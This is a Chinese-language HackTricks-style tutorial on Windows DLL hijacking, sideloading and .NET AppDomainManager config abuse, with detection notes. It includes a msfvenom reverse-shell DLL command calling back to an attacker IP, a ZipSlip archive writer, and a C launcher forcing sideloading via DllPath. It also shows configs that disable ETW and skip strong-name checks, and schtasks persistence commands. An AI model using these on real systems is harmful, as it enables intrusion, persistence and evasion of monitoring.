# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL 劫持

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本信息

DLL 劫持是指操纵受信任的应用程序，使其加载恶意 DLL。该术语涵盖多种手法，例如**DLL 欺骗、注入和侧载**。它主要用于执行代码、实现持久化，以及较少见的权限提升。尽管此处重点讨论权限提升，但无论目标为何，劫持方法都相同。

### <span class="translation-source-anchor" id="common-techniques"></span>常见技术

DLL 劫持有多种方法，具体效果取决于应用程序的 DLL 加载策略：<sup>[[4]](#references)</sup>

1. **DLL 替换**：用恶意 DLL 替换正版 DLL；也可以使用 DLL 代理技术保留原 DLL 的功能。
2. **DLL 搜索顺序劫持**：将恶意 DLL 放在搜索路径中，位置排在正版 DLL 之前，从而利用应用程序的搜索顺序。
3. **幻影 DLL 劫持**：创建恶意 DLL，诱使应用程序将其作为所需但实际不存在的 DLL 加载。
4. **DLL 重定向**：修改 `%PATH%` 等搜索参数，或修改 `.exe.manifest` / `.exe.local` 文件，将应用程序引导至恶意 DLL。
5. **WinSxS DLL 替换**：在 WinSxS 目录中用恶意 DLL 替换正版 DLL；这种方法通常与 DLL 侧载有关。
6. **相对路径 DLL 劫持**：将恶意 DLL 放在用户可控目录中，并与复制的应用程序放在一起，类似于二进制代理执行技术。

应用程序也可以实现**自己的 DLL 加载器**。特权进程可能会枚举名为 `Libraries` 或 `Plugins` 的子目录，并将选定的 DLL 传递给辅助程序，而不受 Windows 常规 DLL 搜索顺序的影响。如果其他账户能够在该特定目录中创建文件，应将其视为审查线索：确认进程身份、目录的有效 ACL、文件选择规则，以及是否存在可触发的加载操作。可写的可执行文件同级目录，并不能证明进程会从该目录加载 DLL。

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>安装后 PE 导入表嫁接

传统侧载不会更改受信任的 PE 文件，而是抢占 DLL 名称解析。**导入表嫁接**则会修改受信任程序已加载的 PE 文件。攻击者会添加一个导入描述符，以及指向攻击者控制的 DLL 的相关查找表/IAT 条目。Windows 递归解析该依赖项时，会映射新增的 DLL，并在原本合法的进程中运行其初始化代码。这是对磁盘上的 PE 文件进行修改，与运行时用钩子替换活动 IAT 函数指针并非同一种操作。<sup>[[31]](#references)[[32]](#references)</sup>

被修改的 PE 文件可以是中间层供应商 DLL，而非用户或任务计划程序启动的可执行文件。可复用的链条如下：<sup>[[32]](#references)</sup>

1. 将正版可执行文件及其依赖项复制到攻击者控制的目录中。
2. 修补一个依赖项的导入结构，使其引用恶意 DLL，同时保留该依赖项预期的导出和正常行为。
3. 配置自动运行项或计划任务，以启动合法可执行文件。加载器会映射被篡改的依赖项，然后映射新导入的 DLL。有关任务枚举，请参阅[利用自动运行项提升权限](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks)。
4. 不要在`DllMain`中执行开销大的工作；观察到的加载器创建了一个工作线程，并在其中继续分阶段解密。

如果供应商的软件包是干净的，且导入修改是在安装后进行的，那么这就不同于供应商端的供应链入侵。对分阶段目录中的每个模块进行分诊，而不只是检查宿主 EXE：将依赖项的导入列表和哈希与已知良好的安装进行比较，验证签名，并调查从意外的可写位置（例如`C:\ProgramData`）启动的供应商二进制文件。指向此类目录中复制的崩溃报告程序或更新程序的计划任务，是一个特别有用的调查切入点。<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager 劫持（`<exe>.config` + 攻击者程序集）

经典 DLL 侧加载并不是让受信任的 **.NET Framework**进程加载攻击者代码的唯一方式。如果目标可执行文件是**托管**应用程序，CLR 还会查找以可执行文件命名的**应用程序配置文件**（例如`Setup.exe.config`）。该文件可以定义自定义**AppDomainManager**。如果配置指向放置在 EXE 旁边的攻击者控制的程序集，CLR 就会在**应用程序的常规代码路径之前**加载该程序集，并在受信任进程中运行。<sup>[[24]](#references)</sup>

根据 Microsoft 的 .NET Framework 配置架构，必须同时存在`<appDomainManagerAssembly>`和`<appDomainManagerType>`，才能使用自定义管理器。<sup>[[16]](#references)[[17]](#references)</sup>

最简配置：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

最简管理器：

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

实用说明：
- 这是**特定于 .NET Framework**的技术。它依赖 CLR 配置解析，而非 Win32 DLL 搜索顺序。
- 宿主必须确实是**托管 EXE**。快速分诊：使用`sigcheck -m target.exe`、`corflags target.exe`，或检查 PE 元数据中的**CLR 运行时标头**。
- 配置文件名必须与可执行文件名完全一致（`<binary>.config`），通常位于**EXE 旁边**。
- 这种方式适用于**已签名的 Microsoft/供应商二进制文件**：受信任的 EXE 保持不变，而恶意托管程序集则在进程内执行。
- 如果你已经拥有可写的安装程序/更新程序目录，可以将 AppDomainManager 劫持用作**第一阶段**，随后再通过经典 DLL 侧加载或反射式加载执行后续阶段。

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>将已签名的 AppDomainManager 类型用作配置文件小工具

上述常见的 AppDomainManager 配置劫持会指向攻击者程序集。另一种 .NET Framework 路径使用一个**已签名程序集**（与宿主一同暂存，或通过其他方式解析），其管理器类型会读取攻击者控制的旁置数据。攻击者仍需控制托管宿主旁边的`.exe.config`及次级文件；所选程序集带有签名，并不意味着其配置输入就是安全的。配置机制是 AppDomainManager 的既有行为，而下文描述的已签名类型链式利用则是在 NetamLoader 分析中观察到的。<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

在该链中，配置会从 `Microsoft.HostIntegration.Connectors` 中选择 `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration`。其初始化过程会在应用程序目录中查找 `fabric.config`。`customType` 条目会指定 `System.Resources.ResXResourceSet`，并将 `Resources.resx` 作为构造函数参数传入，从而触发资源解析器，而无需随附攻击者构建的管理器 DLL。这要求目标上能够解析与 AppFabric 相关的签名程序集和指定的框架类；这并非所有托管 EXE 都具备的通用特性。<sup>[[35]](#references)</sup>配置 AppDomainManager 还要求应用程序具有完全信任权限；否则 CLR 会抛出 `TypeLoadException`。<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` 内容是反序列化的入口，而不只是数据文件；参见 [RESX 到 BinaryFormatter 和 XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)。在报告所述阶段，XAML 加载器还会使用**转换为小写的完整主机命令行**的 SHA-256 哈希值派生 AES 密钥，并将解码后数据块的前 16 个字节用作 IV。因此，使用不同命令行重放这些文件，会在加载下一个 XAML 之前因解密失败而中止。<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager 作为下载器 + 计划任务引导程序

一种实用的入侵模式是将可信的托管 EXE 与恶意的 `*.config` 和恶意的 AppDomainManager DLL 配对使用，后者只充当**小型引导程序**：<sup>[[25]](#references)</sup>

1. 用户从可信的位置（例如 `%USERPROFILE%\Downloads`）启动经过签名的 .NET 安装程序或更新程序。
2. 相邻的配置文件会导致 CLR 在合法应用逻辑启动**之前**加载攻击者程序集。
3. 恶意管理器会执行**路径检查**（例如，只有当宿主 EXE 从 `Downloads` 运行时才继续，并且只允许第二阶段从 `%LOCALAPPDATA%` 运行）。
4. 如果检查通过，它会将真正的有效载荷下载到用户可写路径（例如 `%LOCALAPPDATA%\PerfWatson2.exe`），并通过计划任务建立持久化。

此变体为何值得关注：
- 签名的宿主 EXE 保持不变，因此只对主二进制文件进行哈希值检查的排查可能会漏掉这次入侵。
- 简单的**基于路径的反分析**很常见：将 ZIP/EXE/DLL 三件套移至桌面、Temp 或沙箱路径，可能会刻意破坏整个链。
- 第一阶段的 AppDomainManager DLL 可以保持精简且低调，之后再下载真正的植入程序。

此模式中经常出现的最简持久化示例：

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest`表示该用户/会话下**可用的最高权限**；它本身并不保证能够提升到 SYSTEM。
- 与经典的缺失 DLL 搜索顺序劫持相比，这种技术通常更适合归类为**通过滥用 .NET 配置实现执行/持久化**，尽管操作者经常将两者串联使用。

检测切入点：
- 从**ZIP 解压路径**、`Downloads`、`%TEMP%`或其他用户可写文件夹启动的签名 .NET 可执行文件，并带有**与其同目录放置的** `<exe>.config`。
- 新建的计划任务，其操作指向 `%LOCALAPPDATA%`、`%APPDATA%` 或 `Downloads`，且名称模仿浏览器或供应商的更新程序。
- 短暂运行的托管引导程序会立即下载另一个 EXE，然后启动 `schtasks.exe`。
- 除非可执行文件路径与预期的用户配置文件目录匹配，否则样本会提前退出。

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>劫持现有计划任务以重新启动侧载链

要实现持久化，不要只查找**创建新任务**。某些入侵组织会等待合法安装程序创建**常规更新程序任务**，然后**改写任务操作**，使现有名称、作者和触发器在防御人员看来依然熟悉。

可重复使用的工作流程：
1. 安装或运行合法软件，并找出它通常会创建的任务。
2. 导出任务 XML，并记录当前的 `<Exec><Command>` / `<Arguments>` 值。<sup>[[23]](#references)</sup>
3. 仅替换操作，使任务从用户可写的暂存目录启动你的**可信宿主 EXE**，然后由它侧载真实载荷或通过 AppDomain 加载真实载荷。
4. 重新注册同名任务，而不是创建一个明显的新持久化痕迹。

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

这种做法更隐蔽的原因：
- 任务名称仍可能看起来合法（例如某供应商的更新程序）。
- 由**任务计划程序服务**启动，因此父进程/祖先进程验证通常会看到预期的计划任务启动链，而不是 `explorer.exe`。
- 只搜寻**新任务名称**的 DFIR 团队可能会漏掉这样的任务：其注册早已存在，但操作现在指向 `%LOCALAPPDATA%`、`%APPDATA%` 或其他攻击者控制的路径。

快速排查线索：
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- 将 `C:\Windows\System32\Tasks\*` XML 和 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` 元数据与基线进行比较。
- 当**名称看似供应商更新程序的任务**从**用户可写目录**运行，或启动同目录下带有 `*.config` 文件的 .NET EXE 时发出警报。

> [!TIP]
> 如需了解如何逐步构建攻击链，将 HTML 暂存、AES-CTR 配置和 .NET 植入程序叠加在 DLL 侧载之上，请查看下方工作流程。

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>将侧载阶段绑定到服务命令行

侧载 DLL 所需的不一定只有预期的宿主 EXE 和 DLL 名称。Mandiant 描述了一种加载器，它会将载荷解密与命令行参数及其宿主可执行文件的名称绑定起来。<sup>[[33]](#references)</sup>在之后一条由服务支持的攻击链中，复制来的合法宿主加载了同目录下的 `mscoree.dll`， 该 DLL 导出了 `LockClrVersion`，并且只有在根据服务参数和宿主可执行文件的基本名称推导出 AES-128 密钥后，才会解密其内嵌阶段。每项输入都会截断或以 NUL 填充至 16 字节；逐字节密钥为 `argument XOR embedded_key XOR executable_basename`，随后使用不填充的 AES-CBC 解密载荷。重命名宿主，或在未提供预期参数的情况下启动它，都会改变密钥并阻止此阶段解密，即使 DLL 仍能加载。复现或分析此变体时，请保留完全相同的命令行参数和基本名称。<sup>[[34]](#references)</sup>

这是一种**叠加在常规 DLL 侧加载之上的载荷门控机制**，并非新的 DLL 搜索顺序规则，也不是本身就能实现权限提升的原语。服务的安全上下文决定最终的权限级别。[GitHub issue/文件 C2 工作流](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md)单独记录了后续传输方式。<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>查找缺失的 DLL

在系统中查找缺失 DLL，最常见的方法是运行 Sysinternals 的 [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon)，并**设置** **以下两个筛选条件**：

![常用技术 - 查找缺失的 DLL：在系统中查找缺失 DLL，最常见的方法是运行 Sysinternals 的 Procmon，并设置以下两个筛选条件](<../../../images/image (961).png>)

![常用技术 - 查找缺失的 DLL：在系统中查找缺失 DLL，最常见的方法是运行 Sysinternals 的 Procmon，并设置以下两个筛选条件](<../../../images/image (230).png>)

并且只显示**文件系统活动**：

![常用技术 - 查找缺失的 DLL：并且只显示文件系统活动](<../../../images/image (153).png>)

如果要查找**一般情况下缺失的 DLL**，请让此监视**运行** **几秒钟**。\
如果要查找**特定可执行文件中缺失的 DLL**，请设置另一个筛选条件，例如 **“进程名称”“包含”`<exec name>`**，然后执行该文件并停止捕获事件。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>利用缺失的 DLL

要提升权限，请查找**特权进程尝试从你可写入的位置加载的 DLL**。如果你控制的目录位于包含合法 DLL 的目录之前，或所请求的 DLL 不存在而你可以写入某个搜索目录，就可能出现这种情况。

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL 搜索顺序

**在** [**Microsoft 文档**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **中，你可以找到有关 DLL 具体加载方式的说明。**

**Windows 应用程序**会遵循特定顺序，按照一组**预定义的搜索路径**查找 DLL。如果将恶意 DLL 策略性地放置在这些目录之一中，使其先于合法 DLL 加载，就会产生 DLL 劫持问题。要防止这种情况，可以确保应用程序在引用所需 DLL 时使用绝对路径。

以下是**32 位系统上的 DLL 搜索顺序**：

1. 应用程序加载所在的目录。
2. 系统目录。使用 [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) 函数获取此目录的路径。(_C:\Windows\System32_)
3. 16 位系统目录。没有函数可以获取此目录的路径，但系统仍会搜索该目录。(_C:\Windows\System_)
4. Windows 目录。使用 [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) 函数获取此目录的路径。
   1. (_C:\Windows_)
5. 当前目录。
6. PATH 环境变量中列出的目录。请注意，这不包括由注册表项 **App Paths** 指定的每个应用程序路径。计算 DLL 搜索路径时不会使用 **App Paths** 项。

启用 **SafeDllSearchMode** 时的**默认**搜索顺序。禁用此功能后，当前目录会升至第二位。要禁用此功能，请创建 **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** 注册表值，并将其设为 0（默认情况下已启用）。

如果调用 [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) 函数时使用了 **LOAD_WITH_ALTERED_SEARCH_PATH**，搜索将从可执行模块所在目录开始，该模块正由 **LoadLibraryEx** 加载。

最后，也可以通过绝对路径而非名称加载 DLL。在这种情况下，Windows 只会在该路径查找 DLL 本身；按名称请求的依赖项仍遵循适用的搜索顺序。

还有其他方法可以改变搜索顺序，但这里就不一一说明了。

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>将任意文件写入漏洞串联成缺失 DLL 劫持

**相关技术：** [针对特权修复操作的 oplock 门控挂载点切换](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation)。

1. 使用 **ProcMon** 筛选器（`Process Name` = 目标 EXE，`Path` 以 `.dll` 结尾，`Result` = `NAME NOT FOUND`）收集进程尝试查找但未能找到的 DLL 名称。<sup>[[14]](#references)</sup>
2. 如果二进制文件按**计划任务/服务**运行，将一个同名 DLL 放入**应用程序目录**（搜索顺序第 1 项），该 DLL 就会在下次执行时加载。在一个 .NET 扫描器案例中，进程在从 `C:\Program Files\dotnet\fxr\...` 加载真正的副本之前，先在 `C:\samples\app\` 中查找 `hostfxr.dll`。
3. 构建一个包含任意导出函数的有效载荷 DLL（例如反向 Shell）：`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`。
4. 如果你利用的是**类似 ZipSlip 的任意文件写入**漏洞，可以制作一个 ZIP 文件，其中的条目逃逸出解压目录，使 DLL 落入应用程序文件夹：

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. 将压缩包投放到受监视的收件箱/共享目录；计划任务重新启动进程时，它就会加载恶意 DLL，并以服务帐户身份执行你的代码。

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>通过配置将文件放置到 DLL 侧载目录

远程获取的**资源配置**（而不只是可执行文件更新清单）也能决定客户端将下载的文件保存到何处。在受影响的 Windows 搜狗输入法 16.10 之前的版本中，`SGTool.exe --appid=scdreg -update` 会通过 HTTP 获取品牌词库图标配置。响应使用了 AES-256-CBC，密钥和 IV 嵌入在 `SGTool.exe` 中，因此加密并不能验证服务器身份。控制 DNS 解析或 HTTP 响应的攻击者可以提供替换后的加密配置。其中的下载 URL、对应的 `md5` 值和 `icon` 目标字段可以一并修改；校验和验证的是攻击者选定的文件，而不是其是否来自厂商。<sup>[[36]](#references)</sup>

追踪**配置字段 → 保存的文件 → 执行触发条件**。在此案例中，伪造的图标条目将一个已签名的可执行文件保存为 `\SogouInput\Components\SogouComMgr.exe`，并将一个 DLL 保存为 `\SogouInput\Components\libcef.dll`。后续安装或加载组件时，会启动被替换的管理器，而该管理器会加载相邻的 DLL。或者，合法的管理器在处理 `-invoke BizCenterComBundle BizCenterCom` 时，可以从带版本号的 `\Components\biz_center\<version_number>\` 目录启动已暂存的辅助可执行文件；随后，辅助程序会侧加载相邻的 DLL。这两种方式不能同时使用：第一种会替换第二种所需的管理器。两种方式都可能导致应用程序中断，而且新的组件版本可能绕过已暂存的带版本号目录。代码会在组件的上下文中执行，并非天然拥有提升后的权限。有关相关的未经过身份验证的元数据/校验和边界，请参阅 [自动更新程序劫持](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system)。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>通过 RTL_USER_PROCESS_PARAMETERS.DllPath 强制进行侧加载

一种可确定性地影响新建进程 DLL 搜索路径的高级方法，是在使用 ntdll 的原生 API 创建进程时，设置 RTL_USER_PROCESS_PARAMETERS 中的 DllPath 字段。在此处提供攻击者控制的目录后，如果目标进程按名称解析导入的 DLL（未使用绝对路径，也未使用安全加载标志），就可以强制它从该目录加载恶意 DLL。

核心思路
- 使用 RtlCreateProcessParametersEx 构建进程参数，并提供指向受控文件夹的自定义 DllPath（例如，存放投放器/解包器的目录）。
- 使用 RtlCreateUserProcess 创建进程。当目标二进制文件按名称解析 DLL 时，加载器会在解析过程中查阅提供的 DllPath，即使恶意 DLL 与目标 EXE 不在同一目录，也能可靠地进行侧加载。

Notes/limitations
- 这会影响正在创建的子进程；它不同于只影响当前进程的 SetDllDirectory。
- 目标必须按名称导入 DLL 或调用 LoadLibrary（不能使用绝对路径，也不能使用 LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories）。
- KnownDLLs 和硬编码的绝对路径无法被劫持。转发导出和 SxS 可能会改变优先顺序。

最简 C 示例（ntdll、宽字符串、简化的错误处理）：

<details>
<summary>完整 C 示例：通过 RTL_USER_PROCESS_PARAMETERS.DllPath 强制进行 DLL 侧加载</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

实际使用示例
- 将恶意 xmllite.dll（导出所需函数或代理调用真实 DLL）放入 DllPath 目录。
- 使用上述技术启动已知会按名称查找 xmllite.dll 的已签名二进制文件。加载器会通过所提供的 DllPath 解析导入项，并侧加载你的 DLL。

据观察，这项技术已在真实攻击中用于构建多阶段侧加载链：初始启动器投放一个辅助 DLL，随后该 DLL 会启动一个经 Microsoft 签名且可被劫持的二进制文件，并为其设置自定义 DllPath，以强制从暂存目录加载攻击者的 DLL。<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>通过 `.exe.config` 劫持 .NET AppDomainManager

对于 **.NET Framework** 目标，可以利用应用程序相邻的 **`.exe.config`** 文件，在不修补内存的情况下，于 **`Main()`** 执行之前进行侧加载。攻击者不只依赖 Win32 DLL 搜索顺序，而是将一个合法的 .NET EXE 与恶意配置文件及一个或多个由攻击者控制的程序集放在同一目录。

工作链条如下：<sup>[[15]](#references)[[22]](#references)</sup>
1. 宿主 EXE 启动，随后 **CLR 读取 `<exe>.config`**。
2. 配置设置 **`<appDomainManagerAssembly>`** 和 **`<appDomainManagerType>`**，使运行时实例化攻击者控制的 `AppDomainManager`。
3. 恶意管理器在受信任的宿主进程中获得 **`Main()` 执行前的执行机会**。
4. 同一配置还可以强制 CLR 优先解析本地程序集（例如 `InitInstall.dll`、`Updater.dll`、`uevmonitor.dll`），并在不进行内联补丁的情况下削弱运行时验证和遥测功能。

近期活动中常见的模式（具体嵌套方式可能因指令或 CLR 版本而异）：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

此方法的用途：
- **`<probing privatePath="."/>`** 将程序集解析限制在应用程序目录中，使该文件夹成为可预测的侧载入口。<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** 在 CLR 初始化期间、合法应用程序逻辑运行之前，将执行转入攻击者代码。<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** 可让完全信任的应用程序加载未签名或遭篡改的程序集，而不会因强名称验证失败而受阻。<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** 可避免发布者策略将程序集重定向到较新版本。<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** 可让运行时选择更加确定。<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** 尤其值得关注，因为它通过配置**禁用了 CLR 自身的 ETW 可见性**，而非由植入程序在内存中修补 `EtwEventWrite`。

近期活动中观察到的操作模式：
- 第 1 阶段：投放 `setup.exe`、`setup.exe.config` 和本地程序集。
- 第 2 阶段：将这些文件复制到貌似可信的 **AppData 更新**文件夹，将宿主重命名为类似 `update.exe` 的名称，然后通过**计划任务**重新启动它。
- 第 3 阶段：在加载最终 RAT DLL/导出项之前，验证执行上下文（例如，父进程是否为任务计划程序启动的预期进程 `svchost.exe`）。

搜寻思路：
- 在用户可写位置运行的已签名或其他方面看似合法的 **.NET 可执行文件**，其相邻的 **`.config`** 文件却可疑。
- 包含 `.config` 文件，其中有 **`appDomainManagerAssembly`**、**`appDomainManagerType`**、**`probing privatePath="."`**、**`bypassTrustedAppStrongNames`**，或 **`etwEnable enabled="false"`**。
- 计划任务从 **`%LOCALAPPDATA%`** 或应用专属的 `\bin\update\` 目录重新启动已重命名的更新程序二进制文件。
- 父子进程链中，计划任务启动受信任的 .NET 宿主，而该宿主随即从自身目录加载非供应商提供的程序集。

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows 文档中关于 DLL 搜索顺序的例外

Windows 文档中列出了标准 DLL 搜索顺序的某些例外情况：

- 遇到**与内存中已加载的 DLL 同名的 DLL**时，系统会跳过常规搜索，而是先检查重定向和清单，之后默认使用内存中已有的 DLL。**在这种情况下，系统不会搜索该 DLL**。
- 如果某个 DLL 被识别为当前 Windows 版本的**已知 DLL**，系统将使用该版本的已知 DLL及其所有依赖 DLL，**而不执行搜索**。注册表项 **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** 中保存了这些已知 DLL 的列表。
- 如果**DLL 存在依赖项**，系统搜索这些依赖 DLL 时，会将其视为仅通过**模块名称**指定，而不论最初的 DLL 是否通过完整路径标识。

### <span class="translation-source-anchor" id="escalating-privileges"></span>提升权限

**要求**：

- 找到一个以**不同权限**运行或将要运行的进程（水平或横向移动），该进程**缺少 DLL**。
- 确保对将要**搜索** **DLL**的任意**目录**具有**写入权限**。该位置可能是可执行文件所在目录，也可能是系统路径中的某个目录。

默认情况下，这些前提条件并不常见：特权可执行文件通常不会缺少 DLL 依赖项，而普通用户通常无法写入系统搜索路径目录。不过，配置错误的环境仍可能同时满足这两个条件。\
如果满足这些要求，请查看 [UACME](https://github.com/hfiref0x/UACME) 项目。虽然该项目的主要目标是绕过 UAC，但其中包含针对特定 Windows 版本的 DLL 劫持概念验证代码，通常可以根据你找到的可写目录进行调整。

请注意，你可以通过以下命令**检查文件夹的权限**：<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

并且**检查 PATH 中所有文件夹的权限**：

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

你还可以使用以下命令检查可执行文件的导入项和 DLL 的导出项：

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

